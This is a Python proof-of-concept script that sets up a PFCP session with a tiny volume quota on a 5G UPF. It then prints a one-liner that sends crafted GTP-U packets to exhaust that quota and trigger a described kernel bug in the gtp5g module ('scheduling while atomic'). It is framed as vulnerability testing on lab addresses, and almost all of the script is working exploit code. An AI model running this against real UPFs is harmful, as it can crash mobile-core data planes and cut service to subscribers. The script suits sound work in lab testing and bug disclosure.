#!/usr/bin/env python3
"""setup_pfcp_urr_session.py — PFCP session with URR for GTP-U data plane vuln testing.

Provisions a PFCP session with:
  - PDR matching on F-TEID + SDF filter + OHR
  - FAR with FORW action
  - URR with VOLQU (volume quota) trigger — very low quota (200 bytes)

After ~5-10 normal GTP-U packets, the volume quota is exhausted, triggering
urr_quota_exhaust_action() in gtp5g kernel module. On gtp5g <= v0.8.10, this
calls kzalloc(GFP_KERNEL) in softirq context → BUG: scheduling while atomic.

Usage:
    python setup_pfcp_urr_session.py \\
        --upf-pfcp 10.100.50.241:8805 \\
        --upf-gtpu 10.100.50.233 \\
        --cp-ip 192.168.56.1 \\
        --teid 0x10000001 \\
        --ue-ip 10.45.0.2 \\
        --keep-alive --cleanup-on-exit
"""
import argparse, ipaddress, socket, struct, sys, time

# ── PFCP message types ───────────────────────────────────────────────
_MSG_HEARTBEAT_REQ    = 1
_MSG_HEARTBEAT_RESP   = 2
_MSG_ASSOC_SETUP_REQ  = 5
_MSG_ASSOC_SETUP_RESP = 6
_MSG_SESSION_ESTAB_REQ  = 50
_MSG_SESSION_ESTAB_RESP = 51
_MSG_SESSION_DEL_REQ    = 54
_MSG_SESSION_DEL_RESP   = 55
_MSG_SESSION_REPORT_REQ  = 56
_MSG_SESSION_REPORT_RESP = 57

# ── IE types ─────────────────────────────────────────────────────────
_IE_CREATE_PDR = 1; _IE_PDI = 2; _IE_CREATE_FAR = 3
_IE_CREATE_URR = 6
_IE_CAUSE = 19; _IE_SOURCE_INTERFACE = 20; _IE_F_TEID = 21
_IE_SDF_FILTER = 23; _IE_UE_IP_ADDRESS = 93; _IE_PRECEDENCE = 29
_IE_VOLUME_THRESHOLD = 31; _IE_REPORTING_TRIGGERS = 37
_IE_APPLY_ACTION = 44; _IE_FORWARDING_PARAMETERS = 4
_IE_OUTER_HEADER_CREATION = 84; _IE_PDR_ID = 56; _IE_F_SEID = 57
_IE_NODE_ID = 60; _IE_MEASUREMENT_METHOD = 62
_IE_VOLUME_QUOTA = 73; _IE_URR_ID = 81
_IE_FAR_ID = 108; _IE_RECOVERY_TS = 96
_IE_OUTER_HEADER_REMOVAL = 95

_HDR_NODE = 0x20; _HDR_SESSION = 0x21
_IFACE_ACCESS = 0
_AA_FORW = 0x0200

def _ie(t, v):  return struct.pack('>HH', t, len(v)) + v
def _grp(t, *c): return _ie(t, b''.join(c))

def _node_hdr(msg_type, body, seq=1):
    length = len(body) + 4
    return (struct.pack('>BBH', _HDR_NODE, msg_type, length)
            + struct.pack('>BBB', (seq>>16)&0xFF, (seq>>8)&0xFF, seq&0xFF)
            + b'\x00' + body)

def _session_hdr(msg_type, seid, body, seq=1):
    length = len(body) + 12
    return (struct.pack('>BBH', _HDR_SESSION, msg_type, length)
            + struct.pack('>Q', seid)
            + struct.pack('>BBB', (seq>>16)&0xFF, (seq>>8)&0xFF, seq&0xFF)
            + b'\x00' + body)

def _ie_node_id(ip):
    return _ie(_IE_NODE_ID, b'\x00' + ipaddress.IPv4Address(ip).packed)

def _ie_recovery_ts(ts: int):
    return _ie(_IE_RECOVERY_TS, struct.pack('>I', ts & 0xFFFFFFFF))

def _ie_f_seid(seid, ip):
    return _ie(_IE_F_SEID, b'\x02' + struct.pack('>Q', seid)
               + ipaddress.IPv4Address(ip).packed)

def _ie_f_teid(teid, ip):
    return _ie(_IE_F_TEID, b'\x01' + struct.pack('>I', teid & 0xFFFFFFFF)
               + ipaddress.IPv4Address(ip).packed)

def _ie_outer_header_creation(teid, ip):
    description = struct.pack('>H', 0x0100)  # GTP-U/UDP/IPv4
    return _ie(_IE_OUTER_HEADER_CREATION,
               description + struct.pack('>I', teid & 0xFFFFFFFF)
               + ipaddress.IPv4Address(ip).packed)

def _ie_ue_ip(ip):
    return _ie(_IE_UE_IP_ADDRESS, b'\x02' + ipaddress.IPv4Address(ip).packed)

def _ie_sdf_filter(flow_desc):
    fd = flow_desc.encode('ascii')
    return _ie(_IE_SDF_FILTER, b'\x01\x00' + struct.pack('>H', len(fd)) + fd)

def build_heartbeat_resp(req, ts):
    if len(req) < 8:
        raise ValueError("Heartbeat Request tronqué")
    seq = (req[4] << 16) | (req[5] << 8) | req[6]
    return _node_hdr(_MSG_HEARTBEAT_RESP, _ie_recovery_ts(ts), seq)

def build_assoc_setup(cp_ip, ts, seq=1):
    return _node_hdr(_MSG_ASSOC_SETUP_REQ,
                     _ie_node_id(cp_ip) + _ie_recovery_ts(ts), seq)

def build_session_estab(cp_ip, upf_gtpu_ip, cp_seid, teid, flow_desc,
                        ue_ip='10.45.0.2', vol_quota=200, vol_threshold=100,
                        seq=2):
    # ── PDI ───────────────────────────────────────────────────────
    pdi = _grp(_IE_PDI,
               _ie(_IE_SOURCE_INTERFACE, bytes([_IFACE_ACCESS])),
               _ie_f_teid(teid, upf_gtpu_ip),
               _ie_ue_ip(ue_ip),
               _ie_sdf_filter(flow_desc))

    # ── Create PDR (with URR reference + OHR) ────────────────────
    create_pdr = _grp(_IE_CREATE_PDR,
                      _ie(_IE_PDR_ID, struct.pack('>H', 1)),
                      _ie(_IE_PRECEDENCE, struct.pack('>I', 100)),
                      pdi,
                      _ie(_IE_FAR_ID, struct.pack('>I', 1)),
                      _ie(_IE_URR_ID, struct.pack('>I', 1)),       # ref URR
                      _ie(_IE_OUTER_HEADER_REMOVAL, bytes([0])))   # GTP-U/UDP/IPv4

    # ── Create FAR ───────────────────────────────────────────────
    forwarding_parameters = _grp(
        _IE_FORWARDING_PARAMETERS,
        _ie_outer_header_creation(teid, cp_ip))
    create_far = _grp(_IE_CREATE_FAR,
                      _ie(_IE_FAR_ID, struct.pack('>I', 1)),
                      _ie(_IE_APPLY_ACTION, struct.pack('>H', _AA_FORW)),
                      forwarding_parameters)

    # ── Create URR (volume quota trigger) ────────────────────────
    # Measurement Method: VOLUM (bit 0) = measure volume
    # Reporting Triggers: VOLQU (bit 0 of octet 1) = volume quota exhausted
    #                     VOLTH (bit 4 of octet 1) = volume threshold reached
    # Volume Threshold: flags=0x07 (TOVOL+ULVOL+DLVOL), then 3x uint64
    # Volume Quota: same format
    vol_th_body = (bytes([0x01])    # flags: TOVOL only (bit 0)
                   + struct.pack('>Q', vol_threshold))  # total volume threshold
    vol_qu_body = (bytes([0x01])    # flags: TOVOL only
                   + struct.pack('>Q', vol_quota))       # total volume quota

    create_urr = _grp(_IE_CREATE_URR,
                      _ie(_IE_URR_ID, struct.pack('>I', 1)),
                      _ie(_IE_MEASUREMENT_METHOD, bytes([0x01])),  # VOLUM
                      _ie(_IE_REPORTING_TRIGGERS, struct.pack('>H', 0x1100)),  # VOLTH + VOLQU
                      _ie(_IE_VOLUME_THRESHOLD, vol_th_body),
                      _ie(_IE_VOLUME_QUOTA, vol_qu_body))

    body = (_ie_node_id(cp_ip) + _ie_f_seid(cp_seid, cp_ip)
            + create_pdr + create_far + create_urr)
    return _session_hdr(_MSG_SESSION_ESTAB_REQ, 0, body, seq)

def build_session_del(upf_seid, seq=3):
    return _session_hdr(_MSG_SESSION_DEL_REQ, upf_seid, b'', seq)

def build_session_report_resp(req, upf_seid, cause=1):
    if len(req) < 16:
        raise ValueError("Session Report Request tronqué")
    seq = (req[12] << 16) | (req[13] << 8) | req[14]
    body = _ie(_IE_CAUSE, bytes([cause & 0xFF]))
    return _session_hdr(_MSG_SESSION_REPORT_RESP, upf_seid, body, seq)

def parse_pfcp(data):
    if not data or len(data) < 8:
        return {'type': 'truncated', 'cause': None, 'header_seid': None,
                'up_f_seid': None, 'remote_seid': None, 'sequence': None, 'ok': False}
    flags, msg_type = data[0], data[1]
    has_seid = bool(flags & 0x01)
    names = {1:'heartbeat_req', 2:'heartbeat_resp',
             6:'assoc_setup_resp', 51:'session_estab_resp',
             55:'session_del_resp', 56:'session_report_req'}
    resp_name = names.get(msg_type, f'unknown_{msg_type}')
    cause = None
    seq_off = 12 if has_seid else 4
    sequence = None
    if len(data) >= seq_off + 3:
        sequence = (data[seq_off] << 16) | (data[seq_off+1] << 8) | data[seq_off+2]
    header_seid = None
    up_f_seid = None
    if has_seid and len(data) >= 12:
        header_seid = struct.unpack('>Q', data[4:12])[0]
    ie_offset = 16 if (has_seid and len(data) >= 16) else 8
    while ie_offset + 4 <= len(data):
        try:
            it, il = struct.unpack('>HH', data[ie_offset:ie_offset+4])
            if ie_offset + 4 + il > len(data):
                break
            iv = data[ie_offset+4:ie_offset+4+il]
            if it == _IE_CAUSE and il >= 1:
                cause = iv[0]
            elif it == _IE_F_SEID and il >= 9:
                up_f_seid = struct.unpack('>Q', iv[1:9])[0]
            ie_offset += 4 + il
        except Exception:
            break
    return {'type': resp_name, 'msg_type': msg_type, 'cause': cause,
            'header_seid': header_seid, 'up_f_seid': up_f_seid,
            'remote_seid': up_f_seid if up_f_seid is not None else header_seid,
            'sequence': sequence, 'ok': cause == 1, 'raw': data}

def pfcp_exchange(sock, msg, target, expected_type, ts, expected_seq=None,
                  timeout=5.0, max_rounds=10, debug=False):
    sock.settimeout(timeout)
    sock.sendto(msg, target)
    if debug:
        print(f"    [tx] {len(msg)}B flags=0x{msg[0]:02x} msg_type={msg[1]} "
              f"hex={msg[:min(32,len(msg))].hex()}")
    for attempt in range(max_rounds):
        try:
            data, addr = sock.recvfrom(4096)
        except socket.timeout:
            return {'type':'timeout','ok':False,'cause':None,'remote_seid':None}
        if addr[0] != target[0] or addr[1] != target[1]:
            continue
        parsed = parse_pfcp(data)
        if debug:
            if len(data) >= 2:
                print(f"    [rx] {len(data)}B flags=0x{data[0]:02x} msg_type={data[1]} "
                      f"({parsed['type']}) cause={parsed.get('cause')} "
                      f"seid={parsed.get('remote_seid')} seq={parsed.get('sequence')}")
        if parsed['type'] == 'heartbeat_req':
            try:
                hb = build_heartbeat_resp(data, ts)
            except ValueError:
                continue
            sock.sendto(hb, addr)
            print(f"    → Heartbeat Response envoyé (tentative {attempt+1})")
            continue
        if parsed['type'] == expected_type:
            if expected_seq is not None and parsed.get('sequence') != expected_seq:
                continue
            return parsed
        continue
    return {'type':'timeout','ok':False,'cause':None,'remote_seid':None}

def teardown_session(sock, target, upf_seid, recovery_ts, timeout=5.0, debug=False):
    if upf_seid is None:
        print("    [cleanup] pas d'UPF SEID — Session Deletion ignorée.")
        return
    print(f"    [cleanup] Session Deletion Request (UPF SEID=0x{upf_seid:016X})...")
    resp = pfcp_exchange(sock, build_session_del(upf_seid, seq=3),
                         target, 'session_del_resp', recovery_ts, expected_seq=3,
                         timeout=timeout, debug=debug)
    if resp['type'] == 'session_del_resp' and resp.get('ok'):
        print(f"    [cleanup] ✓ session supprimée.")
    else:
        print(f"    [cleanup] suppression non confirmée ({resp['type']}).")

def main():
    ap = argparse.ArgumentParser(
        description='PFCP session with URR for GTP-U data plane vuln testing')
    ap.add_argument('--upf-pfcp', default='10.100.50.241:8805')
    ap.add_argument('--cp-ip',    default='192.168.56.1')
    ap.add_argument('--teid',     default='0x10000001')
    ap.add_argument('--ue-ip',    default='10.45.0.2')
    ap.add_argument('--sdf',      default='permit out ip from any to assigned')
    ap.add_argument('--upf-gtpu', default='10.100.50.233')
    ap.add_argument('--cp-seid',  default='0xF1000001')
    ap.add_argument('--vol-quota',     type=int, default=200,
                    help='Volume quota in bytes (default: 200)')
    ap.add_argument('--vol-threshold', type=int, default=100,
                    help='Volume threshold in bytes (default: 100)')
    ap.add_argument('--timeout',  type=float, default=5.0)
    ap.add_argument('--debug',    action='store_true')
    ap.add_argument('--keep-alive', action='store_true')
    ap.add_argument('--cleanup-on-exit', action='store_true')
    args = ap.parse_args()

    if args.cleanup_on_exit and not args.keep_alive:
        ap.error("--cleanup-on-exit nécessite --keep-alive")

    host, port_str = args.upf_pfcp.rsplit(':', 1)
    target = (host, int(port_str))
    teid = int(args.teid, 0) & 0xFFFFFFFF
    cp_seid = int(args.cp_seid, 0)
    recovery_ts = 0xEE000001

    print(f"[*] UPF PFCP    : {target[0]}:{target[1]}")
    print(f"[*] UPF GTP-U   : {args.upf_gtpu}")
    print(f"[*] CP IP       : {args.cp_ip}")
    print(f"[*] TEID        : 0x{teid:08X}")
    print(f"[*] UE IP       : {args.ue_ip}")
    print(f"[*] Vol quota   : {args.vol_quota} bytes")
    print(f"[*] Vol threshold: {args.vol_threshold} bytes")
    print(f"[*] URR         : VOLUM + VOLQU + VOLTH triggers")
    print()

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.bind((args.cp_ip, 8805))
    except OSError as e:
        print(f"    ✗ Bind {args.cp_ip}:8805 échoué: {e}")
        sys.exit(1)

    # ── 1. Association Setup ──────────────────────────────────────
    print("[1/2] PFCP Association Setup Request...")
    resp = pfcp_exchange(sock, build_assoc_setup(args.cp_ip, recovery_ts, seq=1),
                         target, 'assoc_setup_resp', recovery_ts, expected_seq=1,
                         timeout=args.timeout, debug=args.debug)
    if not resp.get('ok'):
        print(f"    ✗ Association échouée: {resp['type']}")
        sys.exit(1)
    print(f"    ✓ Association acceptée")

    # ── 2. Session Establishment (PDR + FAR + URR) ────────────────
    print("[2/2] PFCP Session Establishment (PDR + FAR + URR)...")
    print(f"      PDR: F-TEID=0x{teid:08X}, OHR=GTP-U/UDP/IPv4")
    print(f"      FAR: FORW")
    print(f"      URR: volume quota={args.vol_quota}B, threshold={args.vol_threshold}B")
    resp = pfcp_exchange(
        sock,
        build_session_estab(args.cp_ip, args.upf_gtpu, cp_seid, teid,
                            args.sdf, args.ue_ip,
                            vol_quota=args.vol_quota,
                            vol_threshold=args.vol_threshold, seq=2),
        target, 'session_estab_resp', recovery_ts, expected_seq=2,
        timeout=args.timeout, debug=args.debug)

    if not resp.get('ok'):
        sock.close()
        print(f"    ✗ Session Establishment échouée: {resp['type']} cause={resp.get('cause')}")
        sys.exit(1)

    upf_seid = resp['up_f_seid']
    seid_str = f"0x{upf_seid:016X}" if upf_seid else "(absent)"
    print(f"    ✓ Session établie (UPF SEID={seid_str})")
    print()
    print("=" * 60)
    print(f"    Session avec URR prête.")
    print(f"    Volume quota = {args.vol_quota} octets")
    print(f"    Envoyez ~{args.vol_quota // 20 + 5} paquets GTP-U de 50B pour épuiser le quota.")
    print()
    print(f"    # Depuis la VM worker :")
    print(f"    python3 -c \"")
    print(f"    import socket")
    print(f"    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)")
    print(f"    hdr = bytes([0x30, 0xFF, 0x00, 0x3C, 0x10, 0x00, 0x00, 0x01])")
    print(f"    inner = bytes([0x45, 0x00, 0x00, 0x38, 0x00, 0x00, 0x40, 0x00,")
    print(f"                   0x40, 0x11, 0x00, 0x00, 0x0A, 0x2D, 0x00, 0x02,")
    print(f"                   0x08, 0x08, 0x08, 0x08]) + b'\\\\x42' * 36")
    print(f"    for i in range(50):")
    print(f"        s.sendto(hdr + inner, ('{args.upf_gtpu}', 2152))")
    print(f"    print('50 paquets envoyes — verifier dmesg')")
    print(f"    \"")
    print()
    print(f"    # Puis : sudo dmesg | tail -20")
    print("=" * 60)

    if not args.keep_alive:
        sock.close()
        return

    print()
    print("[keep-alive] Réponse aux Heartbeat/Session Report. Ctrl-C pour arrêter.")
    sock.settimeout(30.0)
    hb_count = 0
    try:
        while True:
            try:
                data, addr = sock.recvfrom(4096)
            except socket.timeout:
                continue
            if addr[0] != target[0] or addr[1] != target[1]:
                continue
            parsed = parse_pfcp(data)
            if parsed['type'] == 'heartbeat_req':
                try:
                    sock.sendto(build_heartbeat_resp(data, recovery_ts), addr)
                except ValueError:
                    continue
                hb_count += 1
                if args.debug or hb_count % 10 == 1:
                    print(f"    ← Heartbeat #{hb_count}")
            elif parsed['type'] == 'session_report_req':
                try:
                    resp = build_session_report_resp(data, upf_seid)
                    sock.sendto(resp, addr)
                    print("    ← Session Report Request → Response envoyé")
                except Exception:
                    print("    [keep-alive] Session Report Response failed")
            elif args.debug:
                print(f"    [keep-alive] '{parsed['type']}' ignoré")
    except KeyboardInterrupt:
        print(f"\n[keep-alive] arrêt ({hb_count} heartbeats).")
        if args.cleanup_on_exit:
            teardown_session(sock, target, upf_seid, recovery_ts,
                             args.timeout, args.debug)
    finally:
        sock.close()

if __name__ == '__main__':
    main()
